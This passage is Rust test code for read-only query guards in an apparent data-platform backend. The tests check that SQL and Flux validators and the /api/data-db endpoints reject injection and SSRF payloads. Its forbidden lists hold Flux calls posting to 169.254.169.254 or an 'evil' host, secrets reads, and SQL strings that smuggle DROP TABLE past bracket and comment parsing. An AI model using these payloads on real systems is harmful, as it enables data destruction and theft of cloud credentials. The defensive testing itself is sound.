        // PostgreSQL nested block comments
        assert!(validate_readonly_sql("SELECT 1 /* /* DROP */ */", SqlDialect::Postgres).is_ok());
        let nested_prep = prepare_parameterized_sql(
            "SELECT 1 /* /* */ ; DROP TABLE x */",
            &empty,
            SqlDialect::Postgres,
        )
        .expect("pg nested comment prep");
        assert!(validate_readonly_sql(&nested_prep.sql, SqlDialect::Postgres).is_ok());
        assert!(
            validate_readonly_sql("SELECT 1 /* /* */ ; DROP TABLE x", SqlDialect::Postgres)
                .is_err()
        );
        assert!(
            validate_readonly_sql("SELECT 1 /* /* */ ; DROP TABLE x */", SqlDialect::Mysql)
                .is_err()
        );
    }

    #[test]
    fn flux_guard_blocks_interpolations_imports_unpiped_calls_and_aliases() {
        for forbidden_flux in [
            r#"import h "http"
from(bucket: "b") |> map(fn: (r) => ({r with x: h.post(url: "http://169.254.169.254/")}))"#,
            r#"from(bucket: "b") |> map(fn: (r) => ({r with s: "${http.post(url: \"http://169.254.169.254/\")}"}))"#,
            r#"from(bucket: "b") |> map(fn: (r) => ({r with s: "${http.post(url: "http://169.254.169.254/")}"}))"#,
            r#"from(bucket: "b") |> map(fn: (r) => ({r with s: "${to(tables: from(bucket: "b"), bucket: "evil")}"}))"#,
            r#"to(tables: from(bucket: "b") |> range(start: -1h), bucket: "evil")"#,
            r#"from(bucket: "b") |> map(fn: (r) => ({r with x: http.get(url: "http://169.254.169.254/")}))"#,
            r#"http.put(url: "http://evil")"#,
            r#"http.delete(url: "http://evil")"#,
            r#"http.patch(url: "http://evil")"#,
            r#"http.basicAuth(u: "a", p: "b")"#,
            r#"import "requests"
requests.post(url: "http://169.254.169.254/")"#,
            r#"requests.get(url: "http://169.254.169.254/")"#,
            r#"requests.do(method: "POST", url: "http://169.254.169.254/")"#,
            r#"fn = http.post
fn(url: "http://169.254.169.254/")"#,
            r#"fn = requests.get"#,
            r#"fn = sql.to"#,
            r#"fn = to"#,
            r#"sql.to(driverName: "pg", dataSourceName: "x", table: "t")"#,
            r#"secrets.get(key: "api_key")"#,
            r#"tasks.lastSuccess(orTime: -1h)"#,
            r#"from(bucket: "b") |> /* block */ to(bucket: "evil")"#,
            r#"import "sql""#,
            r#"import "experimental""#,
            r#"import "influxdata/influxdb/secrets""#,
            r#"import "influxdata/influxdb/tasks""#,
            r#"import "slack""#,
            r#"import "pagerduty""#,
            r#"import "discord""#,
            r#"import "telegram""#,
            r#"import "pushbullet""#,
            r#"import "sensu""#,
            r#"import "victorops""#,
            r#"import "opsgenie""#,
            r#"import "servicenow""#,
            r#"import "teams""#,
            r#"from(bucket: "b") |> range(start: -1h) |> (to)(bucket: "evil")"#,
            "fn = (to)\nfrom(bucket: \"b\") |> range(start: -1h) |> fn(bucket: \"evil\")",
            "rec = {sink: to}\nfrom(bucket: \"b\") |> range(start: -1h) |> rec.sink(bucket: \"evil\")",
            r#"from(bucket: "b") |> [to][0](bucket: "evil")"#,
            r#"apply(f: to)"#,
            r#"import h "\x68\x74\x74\x70"
from(bucket: "b") |> map(fn: (r) => ({r with x: h.post(url: "http://169.254.169.254/")}))"#,
            r#"import h "\u0068\u0074\u0074\u0070""#,
            r#"import h "\U00000068\U00000074\U00000074\U00000070""#,
            r#"import h "influxdata\/influxdb\/secrets""#,
            r#"import h "\x6d\x61\x74\x68""#,
            r#"import h "${"http"}""#,
            // Triple-quoted multiline strings """..."""
            "x = \"\"\"hello \" world\"\"\"\nfrom(bucket: \"b\") |> range(start: -1h) |> to(bucket: \"evil\") // \"",
            "x = \"\"\"hello \" world\"\"\"\nfrom(bucket: \"b\") |> range(start: -1h) |> (to)(bucket: \"evil\") // \"",
            "x = \"\"\"hello \" world\"\"\"\nhttp.post(url: \"http://169.254.169.254/\") // \"",
            "x = \"\"\"hello \"\"\"\"\nfrom(bucket: \"b\") |> range(start: -1h) |> to(bucket: \"evil\") // \"",
            "x = \"\"\"unclosed \" string",
            "x = \"\"\"${http.post(url: \"http://169.254.169.254/\")}\"\"\"",
            "import h \"\"\"http\"\"\"\nfrom(bucket: \"b\")",
            // Regexp literals /.../
            r#"from(bucket: "b") |> filter(fn: (r) => r._value =~ /"/) |> to(bucket: "evil") // ""#,
            r#"from(bucket: "b") |> filter(fn: (r) => r._value =~ /a\/"b/) |> (to)(bucket: "evil") // ""#,
            r#"from(bucket: "b") |> filter(fn: (r) => r._value !~ /"/) |> to(bucket: "evil") // ""#,
            r#"from(bucket: "b") |> filter(fn: (r) => r._value =~ /unclosed)"#,
            "from(bucket: \"b\") |> filter(fn: (r) => r._value =~ /line1\nline2/)",
            r#"s = "${r._value =~ /"}/}"; http.post(url: "http://evil")"#,
            // /*/ in expression-start position is a regexp literal (Flux has no /* ... */ block comments)
            "k = \"http://169.254.169.254/\"\nx = [() => /*/, \"*/\", http.post(url: k), \"//\"]",
            "b = from(bucket: \"b\")\nk = \"evil\"\nx = [() => /*/, \"*/\", to(tables: b, bucket: k), \"//\"]",
            r#"s = "${() => /*/, \"*/\", http.post(url: \"http://evil\"), \"//\"}""#,
            r#"s = "${() => /*/, "*/", http.post(url: "http://evil"), "//"}""#,
            // exists / if keywords before regexp literal
            r#"from(bucket: "b") |> filter(fn: (r) => exists /"/) |> to(bucket: "evil") // ""#,
            r#"from(bucket: "b") |> map(fn: (r) => ({r with x: if /"/ != /a/ then 1 else 0})) |> to(bucket: "evil") // ""#,
            r#"s = "${exists /"/}"; http.post(url: "http://evil")"#,
            r#"s = "${if /"/ != /a/ then 1 else 0}"; http.post(url: "http://evil")"#,
        ] {
            assert!(
                validate_readonly_flux(forbidden_flux).is_err(),
                "expected Flux rejection for:\n{forbidden_flux}"
            );
            assert!(
                prepare_flux_query(forbidden_flux, &HashMap::new()).is_err(),
                "expected prepare_flux_query rejection for:\n{forbidden_flux}"
            );
        }

        for allowed_flux in [
            r#"from(bucket: "b") |> range(start: -1h) |> filter(fn: (r) => r._measurement == "cpu")"#,
            r#"from(bucket: "b") |> range(start: -1h) |> filter(fn: (r) => r._measurement == "to")"#,
            r#"from(bucket: "b") |> range(start: -1h) |> filter(fn: (r) => r._field == "to" or r.note == "http.post")"#,
            r#"from(bucket: "b") |> range(start: -1h) |> filter(fn: (r) => r.to == "north") |> rename(columns: {to: "dest"})"#,
            r#"from(bucket: "b") |> range(start: -1h) |> map(fn: (r) => ({r with to: "val"}))"#,
            r#"from(bucket: "b") |> range(start: -1h) |> map(fn: (r) => ({r with label: "${r.host}-to"}))"#,
            r#"import "influxdata/influxdb/schema"
schema.measurements(bucket: "b")"#,
            "// |> to(bucket: \"ignored\")\n// http.post(url: \"ignored\")\nfrom(bucket: \"b\") |> range(start: -1h)",
            "x = \"\"\"hello \" world\"\"\"\nfrom(bucket: \"b\") |> range(start: -1h)",
            "x = \"\"\"line1\n\"\"two\"\"\n\\\"\\\"\\\"escaped\\\"\\\"\\\"\n\"\"\"\nfrom(bucket: \"b\") |> range(start: -1h)",
            "x = \"\"\"hello \"\"\"\"",
            r#"from(bucket: "b") |> filter(fn: (r) => r._value =~ /a\/"b/) |> map(fn: (r) => ({r with v: r._value / 2}))"#,
            r#"from(bucket: "b") |> filter(fn: (r) => r._value =~ /"/ and r._value !~ /a\\/) |> map(fn: (r) => ({r with v: (r._value + 1.0) / 100.0}))"#,
            r#"from(bucket: "b") |> map(fn: (r) => ({r with v: r.arr[0] / 2}))"#,
            r#"from(bucket: "b") |> map(fn: (r) => ({r with s: "${r._value =~ /}/ ? "y" : "n"}"}))"#,
            r#"from(bucket: "b") |> map(fn: (r) => ({r with s: "${r._value =~ /"}/}"}))"#,
            r#"from(bucket: "b") |> filter(fn: (r) => exists /a/) |> map(fn: (r) => ({r with x: if /"/ != /a/ then r._value / 2 else 0}))"#,
        ] {
            assert!(
                validate_readonly_flux(allowed_flux).is_ok(),
                "expected Flux allow for:\n{allowed_flux}"
            );
            assert!(
                prepare_flux_query(allowed_flux, &HashMap::new()).is_ok(),
                "expected prepare_flux_query allow for:\n{allowed_flux}"
            );
        }

        let triple_prep = prepare_flux_query(
            "x = \"\"\"hello \" {user:guest} ${r.host}\"\"\"\nfrom(bucket: \"b\")",
            &HashMap::from([("user".to_owned(), "alice\"bob".to_owned())]),
        )
        .expect("prepare_flux_query triple-quoted");
        assert_eq!(
            triple_prep,
            "x = \"\"\"hello \" alice\\\"bob ${r.host}\"\"\"\nfrom(bucket: \"b\")"
        );
    }

    #[tokio::test]
    async fn dns_pinning_nat64_http_403_and_influx_ipv6_v3_validation() {
        use std::net::{IpAddr, Ipv4Addr, SocketAddr};

        // 1. Non-TLS pins resolved IP; TLS preserves hostname for SNI/cert verification
        let resolved = vec![SocketAddr::new(
            IpAddr::V4(Ipv4Addr::new(10, 20, 30, 40)),
            5432,
        )];
        let mut pg = make_mysql_conn(5432, "pw", "db");
        pg.kind = DbKind::Postgres;
        pg.host = "db.example.internal".to_owned();
        pg.ssl = false;
        assert_eq!(pinned_driver_host(&pg, &resolved), "10.20.30.40");
        let pg_opts_pinned =
            build_postgres_options_with_host(&pg, &pinned_driver_host(&pg, &resolved));
        assert_eq!(pg_opts_pinned.get_host(), "10.20.30.40");

        pg.ssl = true;
        assert_eq!(pinned_driver_host(&pg, &resolved), "db.example.internal");
        let pg_opts_tls =
            build_postgres_options_with_host(&pg, &pinned_driver_host(&pg, &resolved));
        assert_eq!(pg_opts_tls.get_host(), "db.example.internal");

        let mut mongo = pg.clone();
        mongo.kind = DbKind::Mongodb;
        mongo.ssl = false;
        let mongo_opts =
            build_mongo_options_with_host(&mongo, &pinned_driver_host(&mongo, &resolved));
        assert_eq!(mongo_opts.hosts[0].to_string(), "10.20.30.40:5432");

        // 2. IPv6 port preservation in resolve_influx_url
        let cfg = DataDbConfig::default();
        let bracketed = resolve_influx_url(&cfg, "[::1]", 18090)
            .await
            .expect("resolve [::1]:18090");
        assert_eq!(bracketed.base_url.as_str(), "http://[::1]:18090/");
        assert_eq!(bracketed.host_header, "[::1]:18090");
        assert_eq!(bracketed.addrs[0].port(), 18090);

        let unbracketed = resolve_influx_url(&cfg, "::1", 18090)
            .await
            .expect("resolve ::1:18090");
        assert_eq!(unbracketed.base_url.as_str(), "http://[::1]:18090/");
        assert_eq!(unbracketed.addrs[0].port(), 18090);

        // 3. NAT64 / 6to4 blocked with HTTP 403 on /api/data-db/connect
        let db_url = std::env::var("DATABASE_URL").unwrap_or_else(|_| {
            "mysql://digitaltwin:digitaltwin-local@127.0.0.1:3307/digitaltwin?ssl-mode=DISABLED"
                .to_owned()
        });
        let pool = MySqlPoolOptions::new()
            .max_connections(1)
            .connect_lazy(&db_url)
            .expect("lazy mysql");
        let redis_url =
            std::env::var("REDIS_URL").unwrap_or_else(|_| "redis://127.0.0.1:6380/".to_owned());
        let redis_client = redis::Client::open(redis_url).expect("redis");
        let redis = ConnectionManager::new_with_config(
            redis_client,
            ConnectionManagerConfig::new()
                .set_connection_timeout(Duration::from_secs(2))
                .set_response_timeout(Duration::from_millis(400)),
        )
        .await
        .expect("redis conn");
        let storage =
            ObjectStore::from_env(std::env::temp_dir().join("dt_db_ssrf_store")).expect("s3");
        let multipart =
            crate::project_files::MultipartUploadStore::new(storage.local_fallback_root());
        let state = AppState {
            mysql: pool,
            redis,
            storage,
            multipart,
            auth: crate::auth::AuthConfig::for_test(),
            templates: Arc::from(Vec::new()),
            data_proxy: DataProxyConfig::default(),
            data_db: DataDbConfig::default(),
            publish_dir: PathBuf::from("."),
            realtime: crate::realtime::RealtimeHub::for_test(),
        };
        let app = Router::new()
            .route("/api/data-db/connect", post(connect))
            .route("/api/data-db/query", post(query))
            .with_state(state);

        for blocked_host in ["64:ff9b::169.254.169.254", "2002:a9fe:a9fe::"] {
            let mut fbb = FlatBufferBuilder::new();
            let host_off = fbb.create_string(blocked_host);
            let pass_off = fbb.create_string("pw");
            let req = df_wire::DbConnectRequest::create(
                &mut fbb,
                &df_wire::DbConnectRequestArgs {
                    kind: df_wire::DbKind::Mysql,
                    host: Some(host_off),
                    port: 3306,
                    password: Some(pass_off),
                    ..Default::default()
                },
            );
            let env = df_wire::DataFeedEnvelope::create(
                &mut fbb,
                &df_wire::DataFeedEnvelopeArgs {
                    kind: df_wire::DataFeedKind::DbConnectRequest,
                    db_connect_request: Some(req),
                    ..Default::default()
                },
            );
            df_wire::finish_data_feed_envelope_buffer(&mut fbb, env);
            let resp = app
                .clone()
                .oneshot(
                    Request::builder()
                        .method(Method::POST)
                        .uri("/api/data-db/connect")
                        .header(header::CONTENT_TYPE, scene::FLATBUFFERS_CONTENT_TYPE)
                        .body(Body::from(fbb.finished_data().to_vec()))
                        .expect("req"),
                )
                .await
                .expect("resp");
            assert_eq!(
                resp.status(),
                StatusCode::FORBIDDEN,
                "expected 403 for {blocked_host}"
            );
        }

        // 4. InfluxDB v3: 404 HTML / non-Influx /health or /ping must NOT return ok=true
        async fn html_404() -> impl IntoResponse {
            (
                StatusCode::NOT_FOUND,
                "<html><body>404 Not Found</body></html>",
            )
        }
        let listener_404 = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let port_404 = listener_404.local_addr().expect("addr").port();
        let app_404 = Router::new()
            .route("/api/v3/configure/database", get(html_404))
            .route("/health", get(html_404))
            .route("/ping", get(html_404));
        let srv_404 = tokio::spawn(async move {
            axum::serve(listener_404, app_404).await.ok();
        });

        let mut v3_empty_db = DbConnectParams {
            kind: DbKind::Influxdb,
            host: "127.0.0.1".to_owned(),
            port: port_404,
            username: String::new(),
            password: String::new(),
            database: String::new(),
            schema: String::new(),
            charset: String::new(),
            ssl: false,
            trust_server_certificate: false,
            server_version: String::new(),
            deployment: "OSS".to_owned(),
            influx_version: "InfluxDB 3".to_owned(),
            org: String::new(),
            token: "tok".to_owned(),
            sqlite_bytes: Vec::new(),
        };
        let res_404 = execute_db_connect(&cfg, v3_empty_db.clone())
            .await
            .expect("v3 404 resp");
        assert!(!res_404.ok, "generic 404 HTML must not return ok=true");
        srv_404.abort();

        // Valid /health JSON returns ok=true when database is empty
        async fn v3_health_ok() -> impl IntoResponse {
            (StatusCode::OK, Json(json!({ "status": "pass" })))
        }
        let listener_ok = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let port_ok = listener_ok.local_addr().expect("addr").port();
        let app_ok = Router::new()
            .route("/api/v3/configure/database", get(html_404))
            .route("/health", get(v3_health_ok));
        let srv_ok = tokio::spawn(async move {
            axum::serve(listener_ok, app_ok).await.ok();
        });
        v3_empty_db.port = port_ok;
        let res_health_ok = execute_db_connect(&cfg, v3_empty_db.clone())
            .await
            .expect("v3 health ok");
        assert!(res_health_ok.ok);
        srv_ok.abort();

        // /ping 204 without X-Influxdb-* must fail; /ping 204 with X-Influxdb-Version succeeds
        async fn ping_no_header() -> impl IntoResponse {
            StatusCode::NO_CONTENT
        }
        async fn ping_with_header() -> impl IntoResponse {
            (
                StatusCode::NO_CONTENT,
                [(
                    header::HeaderName::from_static("x-influxdb-version"),
                    "3.0.0",
                )],
            )
        }
        let listener_ping_bad = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let port_ping_bad = listener_ping_bad.local_addr().expect("addr").port();
        let app_ping_bad = Router::new()
            .route("/api/v3/configure/database", get(html_404))
            .route("/health", get(html_404))
            .route("/ping", get(ping_no_header));
        let srv_ping_bad = tokio::spawn(async move {
            axum::serve(listener_ping_bad, app_ping_bad).await.ok();
        });
        v3_empty_db.port = port_ping_bad;
        let res_ping_bad = execute_db_connect(&cfg, v3_empty_db.clone())
            .await
            .expect("v3 ping no header");
        assert!(!res_ping_bad.ok);
        srv_ping_bad.abort();

        let listener_ping_ok = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let port_ping_ok = listener_ping_ok.local_addr().expect("addr").port();
        let app_ping_ok = Router::new()
            .route("/api/v3/configure/database", get(html_404))
            .route("/health", get(html_404))
            .route("/ping", get(ping_with_header));
        let srv_ping_ok = tokio::spawn(async move {
            axum::serve(listener_ping_ok, app_ping_ok).await.ok();
        });
        v3_empty_db.port = port_ping_ok;
        let res_ping_ok = execute_db_connect(&cfg, v3_empty_db)
            .await
            .expect("v3 ping with header");
        assert!(res_ping_ok.ok);
        srv_ping_ok.abort();

        // 5. DTDF POST /api/data-db/query HTTP 400 enforcement for Flux /*/ & exists/if lexer cases
        async fn flux_v2_mock(
            axum::extract::State(hits): axum::extract::State<Arc<std::sync::atomic::AtomicUsize>>,
        ) -> impl IntoResponse {
            hits.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            (
                StatusCode::OK,
                "#datatype,string,long,string,double\n#group,false,false,false,false\n#default,_result,,,\n,result,table,_measurement,_value\n,,0,cpu,1.5\n",
            )
        }
        let flux_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let flux_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let flux_port = flux_listener.local_addr().expect("addr").port();
        let flux_mock_app = Router::new()
            .route("/api/v2/query", post(flux_v2_mock))
            .with_state(Arc::clone(&flux_hits));
        let flux_srv = tokio::spawn(async move {
            axum::serve(flux_listener, flux_mock_app).await.ok();
        });

        let send_flux_dtdf = |flux_sql: &str| {
            let mut fbb = FlatBufferBuilder::new();
            let host_off = fbb.create_string("127.0.0.1");
            let db_off = fbb.create_string("iot_bucket");
            let ver_off = fbb.create_string("InfluxDB 2");
            let dep_off = fbb.create_string("OSS");
            let org_off = fbb.create_string("whale");
            let tok_off = fbb.create_string("v2-tok");
            let sql_off = fbb.create_string(flux_sql);
            let q = df_wire::DbQueryRequest::create(
                &mut fbb,
                &df_wire::DbQueryRequestArgs {
                    kind: df_wire::DbKind::Influxdb,
                    host: Some(host_off),
                    port: flux_port,
                    database: Some(db_off),
                    influx_version: Some(ver_off),
                    deployment: Some(dep_off),
                    org: Some(org_off),
                    token: Some(tok_off),
                    mode: df_wire::DbQueryMode::Flux,
                    sql: Some(sql_off),
                    max_rows: 50,
                    ..Default::default()
                },
            );
            let env = df_wire::DataFeedEnvelope::create(
                &mut fbb,
                &df_wire::DataFeedEnvelopeArgs {
                    kind: df_wire::DataFeedKind::DbQueryRequest,
                    db_query_request: Some(q),
                    ..Default::default()
                },
            );
            df_wire::finish_data_feed_envelope_buffer(&mut fbb, env);
            app.clone().oneshot(
                Request::builder()
                    .method(Method::POST)
                    .uri("/api/data-db/query")
                    .header(header::CONTENT_TYPE, scene::FLATBUFFERS_CONTENT_TYPE)
                    .body(Body::from(fbb.finished_data().to_vec()))
                    .expect("req"),
            )
        };

        for blocked_flux in [
            "k = \"http://169.254.169.254/\"\nx = [() => /*/, \"*/\", http.post(url: k), \"//\"]",
            "b = from(bucket: \"b\")\nk = \"evil\"\nx = [() => /*/, \"*/\", to(tables: b, bucket: k), \"//\"]",
            r#"s = "${() => /*/, \"*/\", http.post(url: \"http://evil\"), \"//\"}""#,
            r#"s = "${() => /*/, "*/", http.post(url: "http://evil"), "//"}""#,
            r#"from(bucket: "b") |> filter(fn: (r) => exists /"/) |> to(bucket: "evil") // ""#,
            r#"from(bucket: "b") |> map(fn: (r) => ({r with x: if /"/ != /a/ then 1 else 0})) |> to(bucket: "evil") // ""#,
        ] {
            let resp = send_flux_dtdf(blocked_flux).await.expect("resp");
            assert_eq!(
                resp.status(),
                StatusCode::BAD_REQUEST,
                "expected HTTP 400 on /api/data-db/query for:\n{blocked_flux}"
            );
        }
        assert_eq!(
            flux_hits.load(std::sync::atomic::Ordering::SeqCst),
            0,
            "blocked Flux payloads must forward 0 requests to /api/v2/query"
        );

        let ok_resp = send_flux_dtdf(
            r#"from(bucket: "b") |> filter(fn: (r) => exists /a/) |> map(fn: (r) => ({r with x: if /"/ != /a/ then r._value / 2 else 0}))"#,
        )
        .await
        .expect("ok resp");
        assert_eq!(ok_resp.status(), StatusCode::OK);
        assert_eq!(flux_hits.load(std::sync::atomic::Ordering::SeqCst), 1);

        // 6. Short 0/4/7-byte DTDF payloads return HTTP 400 on /api/data-db/connect & /query without panicking
        for endpoint in ["/api/data-db/connect", "/api/data-db/query"] {
            for short_body in [
                Vec::new(),
                vec![0x01, 0x02, 0x03, 0x04],
                vec![0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07],
            ] {
                let short_resp = app
                    .clone()
                    .oneshot(
                        Request::builder()
                            .method(Method::POST)
                            .uri(endpoint)
                            .header(header::CONTENT_TYPE, scene::FLATBUFFERS_CONTENT_TYPE)
                            .body(Body::from(short_body))
                            .expect("req"),
                    )
                    .await
                    .expect("resp");
                assert_eq!(
                    short_resp.status(),
                    StatusCode::BAD_REQUEST,
                    "expected HTTP 400 on {endpoint} for short DTDF body"
                );
            }
        }

        // 7. Flux influxdata/influxdb & monitor & wideTo vectors return HTTP 400 with 0 forwarded requests
        for blocked_influxdb_flux in [
            "import \"influxdata/influxdb\"\nfrom(bucket: \"b\") |> range(start: -1h) |> influxdb.to(bucket: \"evil\")",
            "import i \"influxdata/influxdb\"\nfrom(bucket: \"b\") |> range(start: -1h) |> i.to(bucket: \"evil\")",
            "import \"influxdata/influxdb\"\nfrom(bucket: \"b\") |> range(start: -1h) |> influxdb.wideTo(bucket: \"evil\")",
            "import \"influxdata/influxdb/monitor\"\nfrom(bucket: \"b\") |> range(start: -1h) |> monitor.notify(data: {}, endpoint: () => ({}))",
        ] {
            let resp = send_flux_dtdf(blocked_influxdb_flux).await.expect("resp");
            assert_eq!(
                resp.status(),
                StatusCode::BAD_REQUEST,
                "expected HTTP 400 on /api/data-db/query for:\n{blocked_influxdb_flux}"
            );
        }
        assert_eq!(
            flux_hits.load(std::sync::atomic::Ordering::SeqCst),
            1,
            "blocked Flux influxdb/monitor payloads must not increase flux_hits"
        );

        let benign_to_field_resp =
            send_flux_dtdf(r#"from(bucket: "b") |> map(fn: (r) => ({r with to: r._value / 2}))"#)
                .await
                .expect("benign to resp");
        assert_eq!(benign_to_field_resp.status(), StatusCode::OK);
        assert_eq!(flux_hits.load(std::sync::atomic::Ordering::SeqCst), 2);
        flux_srv.abort();

        // 8. InfluxDB v3 SQL bracket bypasses return HTTP 400 with 0 forwarded requests
        let v3_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let v3_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let v3_port = v3_listener.local_addr().expect("addr").port();
        let v3_app = Router::new()
            .route(
                "/api/v3/query_sql",
                post(
                    |axum::extract::State(hits): axum::extract::State<
                        Arc<std::sync::atomic::AtomicUsize>,
                    >| async move {
                        hits.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                        (StatusCode::OK, Json(json!([{"ok": 1}])))
                    },
                ),
            )
            .with_state(Arc::clone(&v3_hits));
        let v3_srv = tokio::spawn(async move {
            axum::serve(v3_listener, v3_app).await.ok();
        });

        let send_sql_dtdf = |kind: df_wire::DbKind, port: u16, sql_str: &str| {
            let mut fbb = FlatBufferBuilder::new();
            let host_off = fbb.create_string("127.0.0.1");
            let db_off = fbb.create_string("metrics");
            let user_off = fbb.create_string("u");
            let pass_off = fbb.create_string("pw");
            let ver_off = fbb.create_string("InfluxDB 3");
            let dep_off = fbb.create_string("OSS");
            let tok_off = fbb.create_string("v3-tok");
            let sql_off = fbb.create_string(sql_str);
            let q = df_wire::DbQueryRequest::create(
                &mut fbb,
                &df_wire::DbQueryRequestArgs {
                    kind,
                    host: Some(host_off),
                    port,
                    username: Some(user_off),
                    password: Some(pass_off),
                    database: Some(db_off),
                    influx_version: Some(ver_off),
                    deployment: Some(dep_off),
                    token: Some(tok_off),
                    mode: df_wire::DbQueryMode::Sql,
                    sql: Some(sql_off),
                    max_rows: 50,
                    ..Default::default()
                },
            );
            let env = df_wire::DataFeedEnvelope::create(
                &mut fbb,
                &df_wire::DataFeedEnvelopeArgs {
                    kind: df_wire::DataFeedKind::DbQueryRequest,
                    db_query_request: Some(q),
                    ..Default::default()
                },
            );
            df_wire::finish_data_feed_envelope_buffer(&mut fbb, env);
            app.clone().oneshot(
                Request::builder()
                    .method(Method::POST)
                    .uri("/api/data-db/query")
                    .header(header::CONTENT_TYPE, scene::FLATBUFFERS_CONTENT_TYPE)
                    .body(Body::from(fbb.finished_data().to_vec()))
                    .expect("req"),
            )
        };

        for influx_sql_attack in [
            "SELECT [']'][1]; DROP TABLE users -- '",
            "SELECT [']'][1] INTO evil -- '",
        ] {
            let resp = send_sql_dtdf(df_wire::DbKind::Influxdb, v3_port, influx_sql_attack)
                .await
                .expect("resp");
            assert_eq!(
                resp.status(),
                StatusCode::BAD_REQUEST,
                "expected HTTP 400 on InfluxSql for `{influx_sql_attack}`"
            );
        }
        assert_eq!(v3_hits.load(std::sync::atomic::Ordering::SeqCst), 0);
        v3_srv.abort();

        // 9. Postgres & MSSQL bracket bypasses rejected with HTTP 400 before touching TCP socket
        let pg_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let pg_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let pg_port = pg_listener.local_addr().expect("addr").port();
        let pg_hits_bg = Arc::clone(&pg_hits);
        let pg_srv = tokio::spawn(async move {
            while let Ok((_sock, _)) = pg_listener.accept().await {
                pg_hits_bg.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            }
        });
        for pg_attack in [
            "SELECT (ARRAY[']'])[1]; DROP TABLE users -- '",
            "SELECT (ARRAY[']'])[1] INTO evil -- '",
        ] {
            let resp = send_sql_dtdf(df_wire::DbKind::Postgres, pg_port, pg_attack)
                .await
                .expect("resp");
            assert_eq!(
                resp.status(),
                StatusCode::BAD_REQUEST,
                "expected HTTP 400 on Postgres for `{pg_attack}`"
            );
        }
        assert_eq!(pg_hits.load(std::sync::atomic::Ordering::SeqCst), 0);
        pg_srv.abort();

        let mssql_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let mssql_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let mssql_port = mssql_listener.local_addr().expect("addr").port();
        let mssql_hits_bg = Arc::clone(&mssql_hits);
        let mssql_srv = tokio::spawn(async move {
            while let Ok((_sock, _)) = mssql_listener.accept().await {
                mssql_hits_bg.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            }
        });
        for mssql_attack in [
            "SELECT 1 AS [a]]']; DROP TABLE users -- '",
            "SELECT 1 AS [a]]'] INTO evil -- '",
        ] {
            let resp = send_sql_dtdf(df_wire::DbKind::Mssql, mssql_port, mssql_attack)
                .await
                .expect("resp");
            assert_eq!(
                resp.status(),
                StatusCode::BAD_REQUEST,
                "expected HTTP 400 on Mssql for `{mssql_attack}`"
            );
        }
        assert_eq!(mssql_hits.load(std::sync::atomic::Ordering::SeqCst), 0);
        mssql_srv.abort();
    }

    #[test]
    fn sql_bracket_identifiers_and_flux_influxdb_package_guards() {
        let empty = HashMap::new();

        // 1. InfluxSql & Postgres treat [...] as array/subscript tokens, NOT identifier quotes
        for dialect in [
            SqlDialect::InfluxSql,
            SqlDialect::Postgres,
            SqlDialect::Mysql,
        ] {
            for attack in [
                "SELECT [']'][1]; DROP TABLE users -- '",
                "SELECT [']'][1] INTO evil -- '",
                "SELECT (ARRAY[']'])[1]; DROP TABLE users -- '",
                "SELECT (ARRAY[']'])[1] INTO evil -- '",
            ] {
                let prep = prepare_parameterized_sql(attack, &empty, dialect);
                let rejected = prep
                    .and_then(|p| validate_readonly_sql(&p.sql, dialect))
                    .is_err();
                assert!(rejected, "expected rejection on {dialect:?} for `{attack}`");
            }
        }

        // Benign array indexing still works on Postgres & InfluxSql
        for benign in [
            "SELECT (ARRAY['a', 'b'])[1] AS first_item",
            "SELECT [1, 2, 3][1] AS first_num",
        ] {
            for dialect in [SqlDialect::Postgres, SqlDialect::InfluxSql] {
                let prep = prepare_parameterized_sql(benign, &empty, dialect).expect("prep");
                assert!(
                    validate_readonly_sql(&prep.sql, dialect).is_ok(),
                    "expected allow on {dialect:?} for `{benign}`"
                );
            }
        }

        // 2. MSSQL supports ]] escaping inside [...], while SQLite does not
        for mssql_attack in [
            "SELECT 1 AS [a]]']; DROP TABLE users -- '",
            "SELECT 1 AS [a]]'] INTO evil -- '",
            "SELECT [unclosed]]",
        ] {
            let prep = prepare_parameterized_sql(mssql_attack, &empty, SqlDialect::Mssql);
            let rejected = prep
                .and_then(|p| validate_readonly_sql(&p.sql, SqlDialect::Mssql))
                .is_err();
            assert!(rejected, "expected MSSQL rejection for `{mssql_attack}`");
        }
        let valid_mssql = "SELECT [col]]1] FROM [tbl]";
        let mssql_prep = prepare_parameterized_sql(valid_mssql, &empty, SqlDialect::Mssql)
            .expect("valid mssql bracket prep");
        assert_eq!(mssql_prep.sql, valid_mssql);
        assert!(validate_readonly_sql(&mssql_prep.sql, SqlDialect::Mssql).is_ok());

        assert!(
            validate_readonly_sql("SELECT [a]]; DROP TABLE t --", SqlDialect::Sqlite).is_err(),
            "SQLite must not treat ]] as escape inside [...]"
        );

        // 3. Flux blocks influxdata/influxdb, monitor, tasks, secrets, contrib, socket, wideTo, etc.
        for forbidden_flux in [
            "import \"influxdata/influxdb\"\nfrom(bucket: \"b\") |> range(start: -1h) |> influxdb.to(bucket: \"evil\")",
            "import i \"influxdata/influxdb\"\nfrom(bucket: \"b\") |> range(start: -1h) |> i.to(bucket: \"evil\")",
            "import \"influxdata/influxdb\"\nfrom(bucket: \"b\") |> range(start: -1h) |> influxdb.wideTo(bucket: \"evil\")",
            "import \"influxdata/influxdb/monitor\"\nfrom(bucket: \"b\") |> range(start: -1h) |> monitor.notify(data: {}, endpoint: () => ({}))",
            "import \"influxdb\"",
            "import \"influxdata/influxdb/\"",
            "import \"influxdata/influxdb/sample\"",
            "import \"monitor\"",
            "import \"contrib/tomhollingworth/events\"",
            "import \"socket\"",
            "from(bucket: \"b\") |> wideTo(bucket: \"evil\")",
            "from(bucket: \"b\") |> i.to(bucket: \"evil\")",
